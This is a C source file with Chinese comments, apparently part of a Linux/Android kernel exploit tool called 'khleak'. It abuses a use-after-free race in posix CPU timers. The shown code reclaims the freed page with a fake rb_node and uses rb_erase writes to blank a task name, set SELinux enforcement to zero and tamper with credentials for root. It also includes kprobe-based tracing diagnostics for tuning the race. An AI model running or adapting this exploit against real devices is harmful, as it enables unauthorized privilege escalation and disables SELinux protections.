		LOG("");
		LOG("--- attempt %d/%d%s ---", i, g_sweep ? 24 : attempts,
		    g_sweep ? " phase sweep" : "");
		read_comm(comm, sizeof(comm));
		LOG("[comm] before = \"%s\"", comm);

		g_win_open = 0;	/* 每轮先清零，防上一轮的残留 */
		if (one_uaf(target, plant_cred) == 0) {
			read_comm(comm, sizeof(comm));
			LOG("[comm] after  = \"%s\"", comm);
			read_enforce();

			/*
			 * 【关键】不能只看 one_uaf 返回 0 就宣布成功。
			 * one_uaf 里的判据是“页抢到了 + 僵尸是 SIGKILL”，
			 * 那只证明 reclaim 成功，不证明 rb_erase 真的写到了目标。
			 * 必须验证副作用。
			 */
			if (!strcmp(target_kind, "comm")) {
				if (comm[0] == '\0') {
					LOG("[verify] comm 已被写空 —— rb_erase 写路径确实执行");
					ok = 1;
				} else {
					ERR("[verify] 页抢到了、僵尸也 SIGKILL 了，"
					    "但 comm 没变 —— rb_erase 没落到我们的假 node");
					ERR("[verify] 这与 xring 在 6.18 上遇到的阻塞同型；"
					    "在弄清前不要改 cred");
					/*
					 * 【v25】只有窗口真的打开过，才算是“写没落到点上”。
					 * 窗口没开时 comm 不变是正常的（一个字节都没写），
					 * 把它当 hazard 会让第一轮失败就终止整个命令。
					 */
					if (g_win_open) {
						hazard = 1;
						break;
					}
					LOG("[verify] 但本轮窗口没开（del(head!=0)=0），"
					    "comm 不变属正常，继续下一轮");
				}
			} else if (!strcmp(target_kind, "selinux")) {
				/*
				 * 【必须真实校验】曾经这里直接写 ok = 1（“人工判读”），
				 * 结果 attempts=8 只跑了 1 轮就退出，而那 1 轮
				 * del(head!=0)=0（窗口根本没开），等于什么都没写，
				 * 却打印了“完成：目标已被修改”。
				 *
				 * 现在：只有 enforce 真的变成 0 才算成功，否则继续下一轮。
				 */
				int ef = read_enforce_num();

				LOG("[verify] enforce=%d（已写 8 字节零到 0x%"
				    PRIx64 "）", ef, target);
				if (ef == 0) {
					LOG("[verify] SELinux 已变 Permissive");
					ok = 1;
				} else {
					ERR("[verify] enforce 仍为 %d —— 本轮未生效 "
					    "（看上面 del(head!=0) 是否为 0）", ef);
					/* 同 v25 修正：窗口没开时本来就什么都不该变 */
					if (g_win_open) {
						hazard = 1;
						break;
					}
					LOG("[verify] 本轮窗口没开，继续下一轮");
				}
			} else {
				ok = 1; /* cred：后续另有 uid 验证 */
			}
		} else {
			LOG("[attempt %d] 未命中", i);
			reclaim_release();
		}
		plant_cool();
	}

	LOG("");
	if (hazard) {
		ERR("###########################################################");
		ERR("# ⚠ 危险残留：窗口打开了，但目标没有被改写。               #");
		ERR("#                                                         #");
		ERR("# 意味着 timerqueue 上还挂着那个节点，而它所在的页已经是   #");
		ERR("# 我们的 socket 页（不再属于内核）。后续任何 add/del_timer #");
		ERR("# 遍历到那里都可能往野地址写 → panic。                    #");
		ERR("#                                                         #");
		ERR("# ★ 现在必须【重启手机】。不要在本 boot 继续跑 khleak。    #");
		ERR("# 载体页会刻意保持不释放（释放反而更危险）。              #");
		ERR("###########################################################");
	}
	if (ok)
		LOG("=== 完成：目标已被修改 ===");
	else if (hazard)
		LOG("=== 中止：写入未生效且留下悬挂节点，请重启后再试 ===");
	else
		LOG("=== 未命中或写入未生效，需要调参 ===");

	/*
	 * 非 cred 目标在验证完成后就不再需要持有载体页了（写已经发生）。
	 * 一直开着会把带伪造 rb_node 的页留在系统里，增加后续崩溃风险。
	 *
	 * 【但 hazard 时不能释放】节点还挂在树上，指着这块页。
	 * 一释放，页会被别的数据复用，rb 指针变成垃圾 → 遍历即崩。
	 * 保持不动至少让 rb_node 的三个字段仍是 0（安全空转）。
	 */
	if (!plant_cred && !hazard)
		reclaim_release();

	if (plant_cred && g_cred_kva)
		LOG("[cred] g_cred_kva=0x%" PRIx64, g_cred_kva);

	return ok ? 0 : 1;
}

uint64_t plant_task(void)
{
	return g_task;
}
uint64_t plant_cred_kva(void)
{
	return g_cred_kva;
}

/* ------------------------------------------------------------------ 计数诊断 */

/*
 * 在一轮完整竞态里，数 posix_cpu_timer_del 与 timerqueue_del 各被调了几次。
 *
 * 【为什么需要这个】
 * posix_cpu_timer_del 的反汇编（0xffffffc080198160）：
 *
 *   0x1a0  bl pid_task                 ; p = pid_task(timer->it.cpu.pid, type)
 *   0x1a4  cbz x0, 0x234               ; p == NULL -> return 0（不碰 head）
 *   0x1b4  bl __lock_task_sighand
 *   0x1b8  cbz x0, 0x294               ; sighand == NULL
 *   0x294  ldr x8, [x19, #0x98]        ; head
 *   0x298  cbz x8, 0x2a4
 *   0x29c  brk #0x800                  ; BUG_ON(head) —— 走这里就 panic
 *   0x1dc  ldr x0, [x19, #0x98]        ; head
 *   0x1e0  cbz x0, 0x228               ; head == NULL -> 跳过
 *   0x1e8  bl timerqueue_del           ; 正常摘树
 *   0x1f0  str xzr, [x19, #0x98]       ; head = NULL
 *
 * 即：sighand == NULL 那条路有 BUG_ON，不是 UAF 路径。
 * 唯一能“留下悬挂节点又不崩”的是 pid_task() 返回 NULL 那一支。
 *
 * 于是两个计数就能定位问题：
 *   del == N 且 tq == N   -> 全部正常摘树，pid_task 没返回 NULL
 *   del == N 且 tq <  N   -> 跳过确实发生了，节点留在树里，
 *                            问题在后续遍历为何没碰到它
 *
 * 本模式不抢页、不碰伪造内容，没有崩溃风险。
 */
static int count_kprobe_hits(const char *tag)
{
	int ncpu = cpu_count();
	int total = 0;

	for (int cpu = 0; cpu < ncpu; cpu++) {
		char path[128];
		char line[768];
		FILE *file;

		snprintf(path, sizeof(path),
			 MIRO_TRACE_ROOT "/per_cpu/cpu%d/trace", cpu);
		file = fopen(path, "r");
		if (!file)
			continue;
		while (fgets(line, sizeof(line), file))
			if (strstr(line, tag))
				total++;
		fclose(file);
	}
	return total;
}

/*
 * 统计 trace 里出现 "字段=0x<值>" 且值等于 want 的行数。
 * tag 是事件名前缀（如 "tq:"），field 是 "node"。
 */
static int count_field_eq(const char *tag, const char *field, uint64_t want)
{
	char path[128];
	char line[768];
	char exact[64];
	int ncpu = cpu_count();
	int total = 0;
	int n = snprintf(exact, sizeof(exact), "%s=0x%" PRIx64, field, want);

	if (n <= 0)
		return 0;

	for (int cpu = 0; cpu < ncpu; cpu++) {
		FILE *file;

		snprintf(path, sizeof(path),
			 MIRO_TRACE_ROOT "/per_cpu/cpu%d/trace", cpu);
		file = fopen(path, "r");
		if (!file)
			continue;
		while (fgets(line, sizeof(line), file)) {
			char *hit;

			if (!strstr(line, tag))
				continue;
			hit = strstr(line, exact);
			if (!hit)
				continue;
			total++;
		}
		fclose(file);
	}
	return total;
}

/*
 * 统计 em 事件里返回值【为负】的条数（纯观测，不用于任何判定）。
 *
 * ftrace 的打印格式取决于 spec 里的类型：
 *   ret=$retval:s64 -> ret=-4
 *   ret=$retval:x64 -> ret=0xfffffffffffffffc
 * 所以按数值判负，不靠字符串匹配 "ret=-"。
 */
static int count_ret_negative(void)
{
	char path[128];
	char line[768];
	int ncpu = cpu_count();
	int total = 0;

	for (int cpu = 0; cpu < ncpu; cpu++) {
		FILE *file;

		snprintf(path, sizeof(path),
			 MIRO_TRACE_ROOT "/per_cpu/cpu%d/trace", cpu);
		file = fopen(path, "r");
		if (!file)
			continue;
		while (fgets(line, sizeof(line), file)) {
			const char *p;
			unsigned long long u;

			if (!strstr(line, "em:"))
				continue;
			p = strstr(line, "ret=");
			if (!p)
				continue;
			p += 4;
			if (*p == '-') {
				total++;
				continue;
			}
			u = strtoull(p, NULL, 0);
			if ((long long)u < 0)
				total++;
		}
		fclose(file);
	}
	return total;
}

/*
 * 这行 trace 是不是本工程任务打出来的。
 *
 * 【为什么要过滤】del/pe/ei/tq 都是全局探针，记录里混着整机所有进程的
 * timer 活动。只按事件名计数，会把别人的 timer 当成我们的 victim ——
 * 在“停车需要硬重启”的判据上，这种误判代价太大。
 * comm 前缀均来自本工程：khleak（主进程）、khl-（helper / 子进程）、
 * exe-（exec 线程）、khrkill（killer）。
 */
static int line_is_ours(const char *line)
{
	return strstr(line, "khleak") || strstr(line, "khl-") ||
	       strstr(line, "exe-") || strstr(line, "khrkill");
}

/*
 * 统计 del 事件里 head 非 0 的记录数（= del 入口时仍在树上的 timer 数）。
 * 只算本工程任务自己的记录。
 */
static int count_del_head_nonzero(void)
{
	char path[128];
	char line[768];
	int ncpu = cpu_count();
	int total = 0;

	for (int cpu = 0; cpu < ncpu; cpu++) {
		FILE *file;

		snprintf(path, sizeof(path),
			 MIRO_TRACE_ROOT "/per_cpu/cpu%d/trace", cpu);
		file = fopen(path, "r");
		if (!file)
			continue;
		while (fgets(line, sizeof(line), file)) {
			char *p;

			if (!strstr(line, "del:"))
				continue;
			if (!line_is_ours(line))
				continue;
			p = strstr(line, "head=0x");
			if (!p)
				continue;
			if (strtoull(p + 7, NULL, 16) != 0)
				total++;
		}
		fclose(file);
	}
	return total;
}

/*
 * 在 trace 里找第一行形如 "<tag>...<field>=0x<want>" 与本事件首次出现的相对顺序。
 *
 * 返回：1 = 命中行在 eg 行之前；-1 = 之后；0 = 无法判定（缺行）。
 *
 * 为什么需要：do_exit 里的顺序是
 *   0xb53b4  bl exit_itimers                       <- free 对象
 *   0xb585c  bl release_task -> 0xb47dc exit_group <- 后 erase
 * 所以 tq(node==victim) 落在 eg 之前 => 由 del 在 free 前摘掉（安全）；
 *                          落在 eg 之后 => 由 group 在 free 后摘（UAF）。
 */
static int order_vs_eg(const char *field, uint64_t want)
{
	char path[128];
	char line[768];
	char exact[64];
	int ncpu = cpu_count();
	int n, seen_hit = 0, verdict = 0;

	n = snprintf(exact, sizeof(exact), "%s=0x%" PRIx64, field, want);
	if (n <= 0)
		return 0;

	for (int cpu = 0; cpu < ncpu; cpu++) {
		FILE *file;

		snprintf(path, sizeof(path),
			 MIRO_TRACE_ROOT "/per_cpu/cpu%d/trace", cpu);
		file = fopen(path, "r");
		if (!file)
			continue;
		while (fgets(line, sizeof(line), file)) {
			if (seen_hit)
				continue;
			if (strstr(line, "tq:") && strstr(line, exact)) {
				seen_hit = 1;
				verdict = 1;	/* 命中行已出现，先假定在 eg 前 */
			} else if (strstr(line, "eg:")) {
				if (!seen_hit)
					verdict = -1;	/* eg 先到 */
			}
		}
		fclose(file);
		if (verdict)
			break;
	}
	return seen_hit || verdict ? verdict : 0;
}

/*
 * 按【自己的 comm】或【victim node】过滤后按序打印事件。
 *
 * 【为什么必须过滤】
 * timer softirq（run_posix_cpu_timers）在 cpu0 上每秒约 70 次调
 * timerqueue_del，作用于一个与本次利用无关的 signal 队列
 * （head=0xffffff8b6e30dce0）。这些 <idle>-0 记录会把 trace buffer
 * 前面完全占满，导致 pe/ei/del/mark 全部被挤出显示范围——
 * 实测上一轮打出的 60 行全是 idle 的 tq，一条有用信息也没有。
 *
 * 同样，kprobe 是全局的（mark 抓到的 getpid 可能来自别的进程），
 * 所以计数也不能直接用，必须按 comm 归属。
 *
 * 过滤规则：
 *   - 行里有 "tq:"：只保留 node 等于 victim node 的
 *   - 其它事件：只保留 comm 是本工程任务的（khleak / exe- / khrkill）
 */
static void dump_kernel_order(int cpu, int max, uint64_t node_kva)
{
	char path[128];
	char line[768];
	char want[40];
	FILE *file;
	int shown = 0;

	snprintf(want, sizeof(want), "node=0x%" PRIx64, node_kva);

	snprintf(path, sizeof(path),
		 MIRO_TRACE_ROOT "/per_cpu/cpu%d/trace", cpu);
	file = fopen(path, "r");
	if (!file)
		return;
	LOG("--- cpu%d 本任务事件顺序（其余 softirq 噪声已丢弃）---", cpu);
	while (fgets(line, sizeof(line), file) && shown < max) {
		int ours = line_is_ours(line);

		if (!strstr(line, "ei:") && !strstr(line, "pe:") &&
		    !strstr(line, "eg:") && !strstr(line, "del:") &&
		    !strstr(line, "tq:") && !strstr(line, "mark:") &&
		    !strstr(line, "rs:") && !strstr(line, "tk:") &&
			   !strstr(line, "ems:") && !strstr(line, "emr:"))
			continue;
		if (strstr(line, "tq:")) {
			/* tq 只关心作用于 victim 的那一次 */
			if (node_kva && !strstr(line, want))
				continue;
		} else if (!ours) {
			continue;
		}
		line[strcspn(line, "\r\n")] = '\0';
		LOG("  | %.150s", line);
		shown++;
	}
	fclose(file);
	if (!shown)
		LOG("  | (cpu%d 无本任务匹配行)", cpu);
}

int plant_delcount(uint64_t slide, int attempts, int armed)
{
	g_slide = slide;

	LOG("=== delcount（%s）===", armed ? "armed，有风险" : "safe，零风险");
	LOG("slide=0x%" PRIx64, slide);
	LOG("armed=%d  ntimers=%d  lockers=%d  vma=%d", armed,
	    race_ntimers(), race_lockers_cfg(), race_nvma_cfg());
	if (!armed) {
		LOG("[safe] victim timer 不武装（SIGEV_NONE，不调 timer_settime）");
		LOG("[safe] 节点从未入 rbtree → posix_cpu_timers_exit 树空直接返回");
	} else {
		ERR("[warn] 已武装 victim timer：窗口一旦打开就会留下悬挂节点");
		ERR("[warn] 而本命令不铺页 → rb_erase 会拿未初始化内存做旋转 → panic");
		ERR("[warn] 仅作对照实验用；要看真实 del/tq 才需要它");
	}

	trace_cleanup_all();
	(void)report_orphans(1);
	plant_mark_start();

	race_ipc_alloc();
	race_set_self("/proc/self/exe");

	(void)kprobe_del("kd", "del");
	(void)kprobe_del("kd", "tq");
	{
		char spec[160];

		snprintf(spec, sizeof(spec),
			 "posix_cpu_timer_del head=+0x%x(%%x0):x64 "
			 "tpid=+0x%x(%%x0):x64",
			 MIRO_KITIMER_HEAD, MIRO_KITIMER_IT_PID);
		if (kprobe_add("kd", "del", spec, false))
			ERR("kprobe posix_cpu_timer_del 失败");
	}
	if (kprobe_add("kd", "tq",
		       "timerqueue_del head=%x0:x64 node=%x1:x64", false))
		ERR("kprobe timerqueue_del 失败");
	if (kprobe_add("kd", "eg", "posix_cpu_timers_exit_group", false))
		ERR("kprobe posix_cpu_timers_exit_group 失败（不影响其它判据）");
	/*
	 * exec_mmap 的返回值 —— 直接回答“exec_mmap 到底失败没有”。
	 * 这是整条链的阀门：只有它返回负值，0x506c 的
	 * posix_cpu_timers_exit 才会被跳过，节点才会留在树里。
	 */
	if (kprobe_add("kd", "em", "exec_mmap ret=$retval:s64", true))
		ERR("kretprobe exec_mmap 失败（不影响其它判据）");
	/*
	 * 顺序观测：只需知道谁先谁后，不需要参数。
	 *   ei = exit_itimers（free 的地方）
	 *   pe = posix_cpu_timers_exit（erase 的地方）
	 */
	if (kprobe_add("kd", "ei", "exit_itimers", false))
		ERR("kprobe exit_itimers 失败");
	if (kprobe_add("kd", "pe", "posix_cpu_timers_exit", false))
		ERR("kprobe posix_cpu_timers_exit 失败");
	/*
	 * killer 的时间标记（它在 ESRCH 之后、发 SIGKILL 之前调一次 getpid）。
	 * 用 in-trace 时间戳才能判断 SIGKILL 是否早于 0x506c。
	 */
	if (kprobe_add("kd", "mark", "__arm64_sys_getpid", false))
		ERR("kprobe getpid(marker) 失败");
	/*
	 * ★ 最关键的一个探针：rwsem 的慢路径。
	 *
	 * down_write_killable 的快路径是纯 CAS，不检查信号：
	 *   锁空闲 -> 直接拿到 -> 返回 0，即使 SIGKILL 已挂起。
	 * 只有进慢路径（锁被人持着）才会检查 signal_pending 并返回 -EINTR。
	 *
	 * 所以：若 exec_mmap 期间从未出现慢路径，就说明 locker 没盯住锁，
	 * 那不论 SIGKILL 多及时都不可能有 UAF。
	 */
	if (kprobe_add("kd", "rs", "rwsem_down_write_slowpath", false))
		ERR("kprobe rwsem_down_write_slowpath 失败");
	LOG("probes: del=%d tq=%d eg=%d em=%d ei=%d pe=%d mark=%d rs=%d",
	    kprobe_exists("kd", "del"), kprobe_exists("kd", "tq"),
	    kprobe_exists("kd", "eg"), kprobe_exists("kd", "em"),
	    kprobe_exists("kd", "ei"), kprobe_exists("kd", "pe"),
	    kprobe_exists("kd", "mark"), kprobe_exists("kd", "rs"));

	/*
	 * 【这个子命令干什么】
	 *
	 * 全程只挂探针、不抢页、不写内核内存（safe 模式下还不武装 timer）。
	 * 它只把一轮竞态里几个内核函数的调用情况原样打出来，
	 * 供人自己看，不推导任何结论。
	 */
	int rs_rounds = 0;
	int ran = 0;        /* 真正跑完的轮数（可能因闸门提前 break） */

	for (int a = 1; a <= attempts; a++) {
		pid_t child;
		int status = 0;
		int ndel, ntq, nhead, nvictim, nev, ord;
		int nen = 0, nen_neg = 0;
		int nrs = 0;
		int lockers_seen = 0;
		int nptr = 0;
		uint64_t victim = 0;
		uint64_t node_kva = 0;

		/*
		 * 【开新一轮之前的两道闸】
		 * 这两道闸是后补的：早先的观测路径根本没有它们，
		 * 这是死机的第二个原因。
		 */
		if (plant_over_budget()) {
			ERR("[%d] 已跑 %d 秒，超过预算 %d 秒，中止", a,
			    plant_elapsed_s(), g_budget_s);
			break;
		}
		{
			int left = race_sweep_helpers();

			if (left > 0) {
				ERR("[%d] 上轮有 %d 个 helper 未退出，"
				    "不开新一轮（防 mprotect 叠加死机）", a, left);
				break;
			}
		}

		race_reset();
		(void)buffer_set_kb(8192);

		/* 第一段：建 timer 并取 victim */
		if (ev_arm("kmem", "kmem_cache_alloc"))
			ERR("kmem_cache_alloc arm 失败");
		if (trace_off_on())
			ERR("trace_off_on 失败");

		child = fork();
		if (child == 0) {
			race_child();
			_exit(113);
		}
		if (child < 0) {
			ERR("fork 失败");
			break;
		}

		if (race_wait_phase(1)) {
			ERR("[%d] 子进程未就绪", a);
			kill(child, SIGKILL);
			race_stop_helpers();
			(void)waitpid(child, NULL, 0);
			continue;
		}

		race_set_phase(2);
		if (race_wait_phase(3)) {
			ERR("[%d] timer 没建起来", a);
			kill(child, SIGKILL);
			race_stop_helpers();
			(void)waitpid(child, NULL, 0);
			continue;
		}

		(void)tracing_set(0);
		if (collect_nth(MIRO_TIMER_INDEX, &nptr, &victim) == 0)
			node_kva = victim + MIRO_KITIMER_NODE;
		(void)ev_disarm("kmem", "kmem_cache_alloc");

		/* 第二段：清缓冲，换 del/tq 探针，跑退出路径 */
		(void)buffer_set_kb(4096);
		(void)ev_arm("kd", "del");
		if (ev_arm("kd", "tq"))
			ERR("arm tq 失败");
		(void)ev_arm("kd", "eg");
		(void)ev_arm("kd", "em");
		(void)ev_arm("kd", "ei");
		(void)ev_arm("kd", "pe");
		(void)ev_arm("kd", "mark");
		(void)ev_arm("kd", "rs");
		if (trace_off_on())
			ERR("trace_off_on(2) 失败");

		race_set_phase(4);	/* 放行 execve，killer 会 SIGKILL */
		lockers_seen = race_lockers();
		(void)race_wait_zombie(child, &status);
		(void)waitpid(child, &status, 0);
		(void)tracing_set(0);
		race_stop_helpers();

		nev = count_kprobe_hits("eg:");
		ndel = count_kprobe_hits("del:");
		ntq = count_kprobe_hits("tq:");
		nen = count_kprobe_hits("em:");
		nen_neg = count_ret_negative();
		nhead = count_del_head_nonzero();
		nvictim = node_kva ? count_field_eq("tq:", "node", node_kva) : 0;
		ord = node_kva ? order_vs_eg("node", node_kva) : 0;

		LOG("");
		LOG("[%d] status=%d lockers=%d victim[%d]=0x%" PRIx64
		    " node=0x%" PRIx64,
		    a, status, lockers_seen, race_victim_index(), victim,
		    node_kva);
		LOG("[%d] exec_mmap: 调用 %d 次，返回负值 %d 次", a, nen, nen_neg);
		LOG("[%d] del=%d  del(head!=0)=%d  tq=%d  tq(node==victim)=%d  eg=%d",
		    a, ndel, nhead, ntq, nvictim, nev);
		LOG("[%d] 顺序: tq(node==victim) %s exit_group", a,
		    ord > 0 ? "早于" : (ord < 0 ? "晚于" : "不明"));
		nrs = count_kprobe_hits("rs:");
		LOG("[%d] mark=%d  rs=%d（rs = rwsem 慢路径次数）", a,
		    count_kprobe_hits("mark:"), nrs);
		if (nrs > 0)
			rs_rounds++;
		LOG("[%d] tk=%d  ems=%d  emr=%d（tgkill / exec_mmap 入口 / 返回）",
		    a, count_kprobe_hits("tk:"), count_kprobe_hits("ems:"),
		    count_kprobe_hits("emr:"));
		dump_kernel_order(0, 60, node_kva);

		/*
		 * 【只打印解释，不下结论】
		 *
		 * 本命令全程只挂探针、不抢页、不写内核内存，
		 * 目的就是把一轮竞态里几个内核函数的调用情况原样打出来。
		 * 不推导成功率，也不给“能不能跑”的结论。
		 */
		if (armed) {
			if (nvictim > 0 && ord > 0)
				LOG("[%d] 受害节点在 free 之前被 del 摘掉", a);
			else if (nvictim > 0 && ord < 0)
				LOG("[%d] 受害节点在 free 之后才被 exit_group 摘掉", a);
			else if (nvictim == 0 && nhead > 0)
				LOG("[%d] del 入口时节点还在树，但没见过它的 erase", a);
			else if (nhead == 0)
				LOG("[%d] del 时 head 已为 0：节点在 del 前就被别处摘了", a);
		}

		/*
		 * 【每轮必做：扫残留 helper + 冷却】
		 *
		 * race_stop_helpers() 每个 helper 最多等 2s；一个 locker 正在
		 * 做 120MB mprotect 时 SIGKILL 只是挂起，经常等不够。
		 * 早先的观测路径没有这一步，4 轮下来就能叠出十几个 locker
		 * 同时跑 mprotect —— 这就是 watchdog 死机的直接原因。
		 */
		{
			int left = race_sweep_helpers();

			if (left > 0) {
				ERR("[%d] 仍有 %d 个 helper 未退出，"
				    "停止（不再叠加 mprotect 负载）", a, left);
				break;
			}
		}
		usleep(300000);
		plant_cool();
		ran++;
	}

	(void)kprobe_del("kd", "del");
	(void)kprobe_del("kd", "tq");
	(void)kprobe_del("kd", "eg");
	(void)kprobe_del("kd", "em");
	(void)kprobe_del("kd", "bn");
	(void)kprobe_del("kd", "ei");
	(void)kprobe_del("kd", "pe");
	(void)kprobe_del("kd", "mark");
	(void)kprobe_del("kd", "rs");

	/*
	 * ================= 汇总 =================
	 *
	 * 只列已实打实观测到的数据，不推算命中率。
	 */
	LOG("");
	LOG("================ 观测汇总 ================");
	LOG("模式          : %s", armed ? "armed（有风险）" : "safe（零风险）");
	LOG("轮数          : %d（请求 %d）", ran, attempts);
	LOG("进慢路径      : %d 轮（rs>0 的轮数，纯观测）", rs_rounds);
	LOG("lockers=%d vma=%d ntimers=%d", race_lockers_cfg(),
	    race_nvma_cfg(), race_ntimers());
	LOG("==========================================");
	LOG("本命令只打印观测数据，不做“能不能跑”的判定。");
	LOG("要确认可行性，直接跑 khleak root 看实际结果。");
	return 0;
}
